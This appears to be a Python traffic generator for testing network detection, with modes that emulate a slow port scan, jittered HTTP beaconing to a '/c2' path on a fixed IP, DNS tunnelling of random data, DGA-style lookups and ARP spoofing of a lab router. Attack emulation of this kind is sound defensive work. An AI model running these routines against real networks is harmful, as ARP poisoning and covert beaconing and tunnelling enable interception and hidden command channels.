# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
import base64, os, random, socket, struct, sys, time
m, n = sys.argv[1], int(sys.argv[2]); W = "45.99.0.10"; r = random.Random(118)
def q(name, t):
    s.sendto(struct.pack("!HHHHHH", r.randrange(65536), 0x100, 1, 0, 0, 0) + b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0" + struct.pack("!HH", t, 1), (W, 53))
    try: s.recv(2048)
    except OSError: pass
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1)
if m == "touch":
    for i in range(20, 30):
        c = socket.socket(); c.settimeout(2)
        try: c.connect((f"10.99.0.{i}", n)); c.recv(64)
        except OSError: pass
        c.close(); time.sleep(int(sys.argv[3]))
elif m == "jitter":
    end = time.time() + n
    while time.time() < end:
        c = socket.create_connection((W, 80), 3); c.sendall(b"GET /c2 HTTP/1.0\r\nHost: x\r\n\r\n"); c.recv(100); c.close(); time.sleep(r.uniform(10, 30))
elif m == "tunnel":
    for i in range(n): q(base64.b32encode(os.urandom(30)).decode().strip("=").lower() + f".{i}.t.example.com", 16); time.sleep(.1)
elif m == "dga":
    for i in range(n): q("".join(r.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(14)) + ".com", 1); time.sleep(.5)
elif m == "arp":                                        # claims to be the router, towards one of our own hosts
    p = socket.socket(socket.AF_PACKET, socket.SOCK_RAW); p.bind(("eth0", 0)); me = p.getsockname()[4]
    c = socket.socket(); c.settimeout(2); c.connect(("10.99.0.29", 22)); c.close()
    v = next(bytes.fromhex(l.split()[3].replace(":", "")) for l in open("/proc/net/arp") if l.startswith("10.99.0.29 "))
    f = v + me + b"\x08\x06" + struct.pack("!HHBBH", 1, 0x800, 6, 4, 2) + me + bytes([10, 99, 0, 1]) + v + bytes([10, 99, 0, 29])
    for i in range(n): p.send(f + bytes(18)); time.sleep(1)
